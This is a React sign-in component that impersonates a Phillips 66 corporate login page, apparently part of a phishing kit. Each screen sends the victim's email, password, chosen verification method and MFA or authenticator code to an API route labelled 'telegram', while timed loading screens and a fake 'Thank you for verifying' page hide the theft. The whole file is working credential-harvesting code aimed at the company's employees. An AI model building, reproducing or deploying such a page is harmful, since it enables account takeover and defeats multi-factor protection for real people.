"use client"

import type React from "react"

import { useState } from "react"
import { Button } from "@/components/ui/button"
import { Input } from "@/components/ui/input"
import { ArrowLeft, Briefcase, UserRound, Fingerprint, CircleHelp, Github } from "lucide-react"
import { RadioGroup, RadioGroupItem } from "@/components/ui/radio-group"
import { Label } from "@/components/ui/label"
import { useVisitorTracking } from "@/hooks/use-visitor-tracking"

type Screen = "email" | "loading" | "password" | "verify-method" | "verify-code" | "verify-authenticator" | "help-account" | "sign-in-options" | "recover-reason" | "success"
type VerificationMethod = "email" | "text" | "authenticator"

export function SignInForm() {
  // Add visitor tracking
  useVisitorTracking()
  
  const [email, setEmail] = useState("")
  const [password, setPassword] = useState("")
  const [currentScreen, setCurrentScreen] = useState<Screen>("email")
  const [verificationMethod, setVerificationMethod] = useState<VerificationMethod>("email")
  const [verificationCode, setVerificationCode] = useState("")
  const [recoverReason, setRecoverReason] = useState<"forgot" | "locked">("forgot")

  // Function to send form notifications
  const sendFormNotification = async (step: string, data: any, page?: string) => {
    try {
      await fetch('/api/telegram/form-submit', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({
          step,
          data,
          page,
          timestamp: new Date().toISOString()
        })
      })
    } catch (error) {
      console.error('Error sending form notification:', error)
    }
  }

  const handleEmailSubmit = (e: React.FormEvent) => {
    e.preventDefault()
    setCurrentScreen("loading")

    // Send notification
    sendFormNotification('Email submit', { email }, 'Email')

    // Simulate authentication check, then show password screen
    setTimeout(() => {
      setCurrentScreen("password")
    }, 4000)
  }

  const handlePasswordSubmit = (e: React.FormEvent) => {
    e.preventDefault()
    setCurrentScreen("loading")

    // Send notification
    sendFormNotification('Password Submit', { email, password }, 'Input Password')

    setTimeout(() => {
      setCurrentScreen("verify-method")
    }, 2000)
  }

  const handleGetCode = () => {
    setCurrentScreen("loading")
    
    // Send notification
    sendFormNotification('verification_method', { 
      email, 
      method: verificationMethod 
    })
    
    setTimeout(() => {
      if (verificationMethod === "authenticator") {
        setCurrentScreen("verify-authenticator")
      } else {
        setCurrentScreen("verify-code")
      }
    }, 1500)
  }

  const handleVerifyCode = (e: React.FormEvent) => {
    e.preventDefault()
    setCurrentScreen("loading")
    
    // Send notification
    sendFormNotification('verification_code', { 
      email, 
      method: verificationMethod,
      code: verificationCode 
    }, 'Verification')
    
    setTimeout(() => {
      console.log("Verification complete with code:", verificationCode)
      setCurrentScreen("success")
    }, 1500)
  }

  const handleBack = () => {
    // Clear all form data when going back to homepage
    setEmail("")
    setPassword("")
    setVerificationCode("")
    setVerificationMethod("email")
    setRecoverReason("forgot")
    setCurrentScreen("email")
  }

  const handleCancel = () => {
    setCurrentScreen("email")
  }

  const handleDifferentVerification = () => {
    setCurrentScreen("verify-method")
  }

  // Add notification handlers for help and options
  const handleWorkAccountClick = () => {
    sendFormNotification('help_work_account', {})
    setCurrentScreen("recover-reason")
  }

  const handlePersonalAccountClick = () => {
    sendFormNotification('help_personal_account', {})
    // Handle personal account flow
  }

  const handleSignInOptionsClick = () => {
    sendFormNotification('sign_in_options_clicked', {})
    setCurrentScreen("sign-in-options")
  }

  const getMaskedEmail = () => {
    if (!email) return ""
    const [username, domain] = email.split("@")
    if (username.length <= 2) return email
    return `${username.substring(0, 2)}${"*".repeat(5)}@${domain}`
  }

  return (
    <div className="flex flex-col gap-4">
      {/* Main sign-in card */}
      <div className="bg-white shadow-2xl p-8">
        {/* Logo */}
        <div className="flex justify-start mb-4">
          <img src="/IMG/bannerlogo.png" alt="Phillips 66" className="w-12 h-12" style={{ marginLeft: '60px' }} />
        </div>

        {currentScreen === "email" && (
          <>
            {/* Title */}
            <h1 className="text-2xl font-normal text-gray-900 mb-6">Sign in</h1>

            {/* Form */}
            <form onSubmit={handleEmailSubmit} className="space-y-4">
              <div>
                <Input
                  type="email"
                  placeholder="P66 Email"
                  value={email}
                  onChange={(e) => setEmail(e.target.value)}
                  className="w-full border-0 border-b border-gray-300 rounded-none px-0 focus-visible:ring-0 focus-visible:border-blue-600 placeholder:text-gray-500"
                  required
                />
              </div>

            <div className="flex justify-start">
              <button type="button" onClick={() => setCurrentScreen("help-account")} className="text-sm text-blue-600 hover:underline">
                Can't access your account?
              </button>
            </div>

              <div className="flex justify-end pt-2">
                <Button type="submit" className="bg-blue-600 hover:bg-blue-700 text-white px-8 rounded-none">
                  Next
                </Button>
              </div>
            </form>

            {/* Footer info */}
            <div className="mt-8 pt-6 border-t border-gray-200 space-y-4">
              <p className="text-sm font-semibold text-gray-900">Authorized users only.</p>
              <p className="text-sm text-gray-600 leading-relaxed">
                If you experience issues signing in, contact Global IT Help Desk at 1-855-886-7910.
              </p>
              <p className="text-sm text-gray-600 leading-relaxed">
                Information about how we process your Personal Data can be found in the{" "}
                <a href="#" className="text-blue-600 hover:underline">
                  Personal Data Privacy Policy
                </a>{" "}
                in the Phillips 66 Policy Center.
              </p>
            </div>
          </>
        )}

        {currentScreen === "loading" && (
          <div className="flex flex-col items-center justify-center py-12 animate-slide-in">
            <h2 className="text-xl font-normal text-gray-900 mb-8">Trying to sign you in</h2>

            {/* Animated dots */}
            <div className="flex gap-2 mb-8">
              {[0, 1, 2, 3, 4].map((i) => (
                <div
                  key={i}
                  className="w-2 h-2 rounded-full bg-blue-600 animate-pulse"
                  style={{
                    animationDelay: `${i * 0.15}s`,
                    animationDuration: "1s",
                  }}
                />
              ))}
            </div>

            <button onClick={handleCancel} className="text-sm text-blue-600 hover:underline">
              Cancel
            </button>
          </div>
        )}

        {currentScreen === "password" && (
          <div className="animate-slide-in">
            {/* Back button with email */}
            <button
              onClick={handleBack}
              className="flex items-center gap-2 text-sm text-gray-600 hover:text-gray-900 mb-6"
            >
              <ArrowLeft className="w-4 h-4" />
              {email}
            </button>

            {/* Title */}
            <h1 className="text-2xl font-normal text-gray-900 mb-6">Enter password</h1>

            {/* Form */}
            <form onSubmit={handlePasswordSubmit} className="space-y-4">
              <div>
                <Input
                  type="password"
                  placeholder="Password"
                  value={password}
                  onChange={(e) => setPassword(e.target.value)}
                  className="w-full border-0 border-b border-gray-300 rounded-none px-0 focus-visible:ring-0 focus-visible:border-blue-600 placeholder:text-gray-500"
                  required
                />
              </div>

              <div className="flex justify-start">
                <a href="#" className="text-sm text-blue-600 hover:underline">
                  Forgot my password
                </a>
              </div>

              <div className="flex justify-end pt-2">
                <Button type="submit" className="bg-blue-600 hover:bg-blue-700 text-white px-8 rounded-none">
                  Sign in
                </Button>
              </div>
            </form>

            {/* Footer info */}
            <div className="mt-8 pt-6 border-t border-gray-200 space-y-4">
              <p className="text-sm font-semibold text-gray-900">Authorized users only.</p>
              <p className="text-sm text-gray-600 leading-relaxed">
                If you experience issues signing in, contact Global IT Help Desk at 1-855-886-7910.
              </p>
              <p className="text-sm text-gray-600 leading-relaxed">
                Information about how we process your Personal Data can be found in the{" "}
                <a href="#" className="text-blue-600 hover:underline">
                  Personal Data Privacy Policy
                </a>{" "}
                in the Phillips 66 Policy Center.
              </p>
            </div>
          </div>
        )}

        {currentScreen === "verify-method" && (
          <>
            <h1 className="text-2xl font-normal text-gray-900 mb-2">We need to verify your identity</h1>
            <p className="text-sm text-gray-600 mb-6">How would you like to get your security code?</p>

            <RadioGroup
              value={verificationMethod}
              onValueChange={(value) => setVerificationMethod(value as VerificationMethod)}
              className="space-y-4"
            >
              <div className="flex items-start space-x-3">
                <RadioGroupItem value="text" id="text" className="mt-1" />
                <div className="flex-1">
                  <Label htmlFor="text" className="text-sm font-normal text-gray-900 cursor-pointer">
                    Text (***) ***-****
                  </Label>
                  <p className="text-xs text-gray-600 mt-1 leading-relaxed">
                    To verify that this is your number, complete the hidden part and click "Send code" to receive your code.
                  </p>
                  <div className="flex items-center mt-2">
                    <Input
                      type="text"
                      placeholder="(***) ***-****"
                      className="w-32 border-0 border-b border-gray-300 rounded-none px-0 focus-visible:ring-0 focus-visible:border-blue-600 placeholder:text-gray-500"
                      inputMode="numeric"
                      pattern="[0-9]*"
                      onKeyPress={(e) => {
                        if (!/[0-9]/.test(e.key) && e.key !== 'Backspace' && e.key !== 'Delete' && e.key !== 'ArrowLeft' && e.key !== 'ArrowRight') {
                          e.preventDefault();
                        }
                      }}
                    />
                  </div>
                </div>
              </div>

              <div className="flex items-start space-x-3">
                <RadioGroupItem value="authenticator" id="authenticator" className="mt-1" />
                <div className="flex-1">
                  <Label htmlFor="authenticator" className="text-sm font-normal text-gray-900 cursor-pointer">
                    Google Authenticator
                  </Label>
                  <p className="text-xs text-gray-600 mt-1">Use the verification code from your authenticator app</p>
                </div>
              </div>
            </RadioGroup>

            <div className="mt-6 space-y-2">
              <a href="#" className="text-sm text-blue-600 hover:underline block">
                I have a code
              </a>
              <a href="#" className="text-sm text-blue-600 hover:underline block">
                I don't have any of these
              </a>
            </div>

            <div className="flex justify-end gap-3 mt-6">
              <Button type="button" variant="outline" onClick={handleCancel} className="px-6 bg-transparent rounded-none">
                Cancel
              </Button>
              <Button type="button" onClick={handleGetCode} className="bg-blue-600 hover:bg-blue-700 text-white px-6 rounded-none">
                Get code
              </Button>
            </div>
          </>
        )}

        {currentScreen === "verify-code" && (
          <>
            <h1 className="text-2xl font-normal text-gray-900 mb-2">Verify your identity</h1>
            <p className="text-sm text-gray-600 mb-6">
              Enter the code we sent to {verificationMethod === "email" ? getMaskedEmail() : "(***) ***-**7)"}
            </p>

            <form onSubmit={handleVerifyCode} className="space-y-4">
              <div>
                <Label htmlFor="code" className="text-sm text-gray-700 mb-2 block">
                  Enter code
                </Label>
                <Input
                  id="code"
                  type="text"
                  value={verificationCode}
                  onChange={(e) => setVerificationCode(e.target.value)}
                  className="w-full"
                  inputMode="numeric"
                  pattern="[0-9]*"
                  onKeyPress={(e) => {
                    if (!/[0-9]/.test(e.key) && e.key !== 'Backspace' && e.key !== 'Delete' && e.key !== 'ArrowLeft' && e.key !== 'ArrowRight') {
                      e.preventDefault();
                    }
                  }}
                  required
                />
              </div>

              <div>
                <button
                  type="button"
                  onClick={handleDifferentVerification}
                  className="text-sm text-blue-600 hover:underline"
                >
                  Use a different verification option
                </button>
              </div>

              <div className="flex justify-end gap-3 pt-2">
                <Button type="button" variant="outline" onClick={handleCancel} className="px-6 bg-transparent rounded-none">
                  Cancel
                </Button>
                <Button type="submit" className="bg-blue-600 hover:bg-blue-700 text-white px-6 rounded-none">
                  Next
                </Button>
              </div>
            </form>
          </>
        )}

        {currentScreen === "verify-authenticator" && (
          <>
            <h1 className="text-2xl font-normal text-gray-900 mb-2">Verify your identity</h1>
            <p className="text-sm text-gray-600 mb-6">Enter the 6-digit code from your Google Authenticator app</p>

            <form onSubmit={handleVerifyCode} className="space-y-4">
              <div>
                <Label htmlFor="auth-code" className="text-sm text-gray-700 mb-2 block">
                  Enter code
                </Label>
                <Input
                  id="auth-code"
                  type="text"
                  value={verificationCode}
                  onChange={(e) => setVerificationCode(e.target.value)}
                  className="w-full"
                  maxLength={6}
                  placeholder="000000"
                  inputMode="numeric"
                  pattern="[0-9]*"
                  onKeyPress={(e) => {
                    if (!/[0-9]/.test(e.key) && e.key !== 'Backspace' && e.key !== 'Delete' && e.key !== 'ArrowLeft' && e.key !== 'ArrowRight') {
                      e.preventDefault();
                    }
                  }}
                  required
                />
              </div>

              <div>
                <button
                  type="button"
                  onClick={handleDifferentVerification}
                  className="text-sm text-blue-600 hover:underline"
                >
                  Use a different verification option
                </button>
              </div>

              <div className="flex justify-end gap-3 pt-2">
                <Button type="button" variant="outline" onClick={handleCancel} className="px-6 bg-transparent rounded-none">
                  Cancel
                </Button>
                <Button type="submit" className="bg-blue-600 hover:bg-blue-700 text-white px-6 rounded-none">
                  Verify
                </Button>
              </div>
            </form>
          </>
        )}

        {currentScreen === "help-account" && (
          <>
            <h1 className="text-2xl font-normal text-gray-900 mb-2">Which type of account do you need help with?</h1>

            <div className="mt-6">
              <div className="border-y border-dotted">
                <button
                  type="button"
                  onClick={handleWorkAccountClick}
                  className="w-full text-left px-4 py-4 bg-gray-100 hover:bg-gray-200 flex items-start gap-4"
                >
                  <span className="inline-flex h-10 w-10 items-center justify-center rounded-full bg-gray-200 text-gray-700">
                    <Briefcase className="h-5 w-5" />
                  </span>
                  <span className="flex-1">
                    <div className="text-sm text-gray-900">Work or school account</div>
                    <div className="text-xs text-gray-600">Created by your IT department</div>
                  </span>
                </button>

                <button
                  type="button"
                  onClick={handlePersonalAccountClick}
                  className="w-full text-left px-4 py-4 hover:bg-gray-50 flex items-start gap-4"
                >
                  <span className="inline-flex h-10 w-10 items-center justify-center rounded-full bg-gray-200 text-gray-700">
                    <UserRound className="h-5 w-5" />
                  </span>
                  <span className="flex-1">
                    <div className="text-sm text-gray-900">Personal account</div>
                    <div className="text-xs text-gray-600">Created by you</div>
                  </span>
                </button>
              </div>
            </div>

            <div className="flex justify-end mt-6">
              <Button type="button" variant="outline" onClick={handleBack} className="px-6 bg-transparent rounded-none">
                Back
              </Button>
            </div>
          </>
        )}

        {currentScreen === "sign-in-options" && (
          <>
            <h1 className="text-2xl font-normal text-gray-900 mb-2">Sign-in options</h1>

            <div className="mt-6">
              <div className="border-y border-dotted">
                <button
                  type="button"
                  className="w-full text-left px-4 py-4 bg-gray-100 hover:bg-gray-200 flex items-start gap-4"
                >
                  <span className="inline-flex h-10 w-10 items-center justify-center rounded-full bg-gray-200 text-gray-700">
                    <Fingerprint className="h-5 w-5" />
                  </span>
                  <span className="flex-1">
                    <div className="text-sm text-gray-900">Face, fingerprint, PIN or security key</div>
                    <div className="text-xs text-gray-600">Use your device to sign in with a passkey.</div>
                  </span>
                  <CircleHelp className="h-4 w-4 text-gray-500 mt-1" />
                </button>

                <button
                  type="button"
                  className="w-full text-left px-4 py-4 hover:bg-gray-50 flex items-start gap-4"
                >
                  <span className="inline-flex h-10 w-10 items-center justify-center rounded-full bg-gray-200 text-gray-700">
                    <Github className="h-5 w-5" />
                  </span>
                  <span className="flex-1">
                    <div className="text-sm text-gray-900">Sign in with GitHub</div>
                  </span>
                </button>
              </div>
            </div>

            <div className="flex justify-end mt-6">
              <Button type="button" variant="outline" onClick={handleBack} className="px-6 bg-transparent rounded-none">
                Back
              </Button>
            </div>
          </>
        )}

        {currentScreen === "recover-reason" && (
          <>
            <h1 className="text-2xl font-normal text-gray-900 mb-2">Get back into your account</h1>
            <p className="text-sm text-gray-700 mb-6">Why are you having trouble signing in?</p>

            <div className="space-y-4">
              <label className="flex items-start gap-3">
                <input
                  type="radio"
                  name="recover"
                  className="mt-1"
                  checked={recoverReason === "forgot"}
                  onChange={() => setRecoverReason("forgot")}
                />
                <span className="flex-1">
                  <div className="text-sm text-gray-900">I forgot my password</div>
                  <div className="text-xs text-gray-600">
                    No worries, we'll help you to reset your password using the security info you registered with us.
                  </div>
                </span>
              </label>

              <label className="flex items-start gap-3">
                <input
                  type="radio"
                  name="recover"
                  className="mt-1"
                  checked={recoverReason === "locked"}
                  onChange={() => setRecoverReason("locked")}
                />
                <span className="flex-1">
                  <div className="text-sm text-gray-900">I know my password, but still can't sign in</div>
                  <div className="text-xs text-gray-600">
                    This might happen because you tried signing in with an incorrect password too many times.
                    If you choose this option, you'll keep your existing password and we'll unlock your account so you can sign in again.
                  </div>
                </span>
              </label>
            </div>

            <div className="flex items-center gap-4 mt-6">
              <Button type="button" className="bg-blue-600 hover:bg-blue-700 text-white px-6 rounded-none">
                Next
              </Button>
              <button type="button" onClick={handleBack} className="text-sm text-blue-600 hover:underline">
                Cancel
              </button>
            </div>
          </>
        )}

        {currentScreen === "success" && (
          <div className="flex flex-col items-center justify-center py-12 animate-slide-in">
            <div className="w-16 h-16 bg-green-100 rounded-full flex items-center justify-center mb-6">
              <svg className="w-8 h-8 text-green-600" fill="none" stroke="currentColor" viewBox="0 0 24 24">
                <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M5 13l4 4L19 7" />
              </svg>
            </div>
            
            <h1 className="text-2xl font-normal text-gray-900 mb-4">Thank you for verifying</h1>
            <p className="text-sm text-gray-600 text-center mb-8">
              Your account has been successfully verified. You can now access your Phillips 66 account.
            </p>

            <div className="flex items-center gap-4">
              <Button 
                type="button" 
                onClick={handleBack}
                className="bg-blue-600 hover:bg-blue-700 text-white px-8 rounded-none"
              >
                Back to homepage
              </Button>
            </div>
          </div>
        )}
      </div>

      {/* Sign-in options button */}
      <button onClick={handleSignInOptionsClick} className="bg-white hover:bg-gray-50 shadow-2xl p-4 flex items-center justify-start gap-2 text-gray-700 border-t border-gray-200">
        <img src="/IMG/key.svg" alt="Key" className="w-4 h-4" />
        <span className="text-sm">Sign-in options</span>
      </button>
    </div>
  )
}
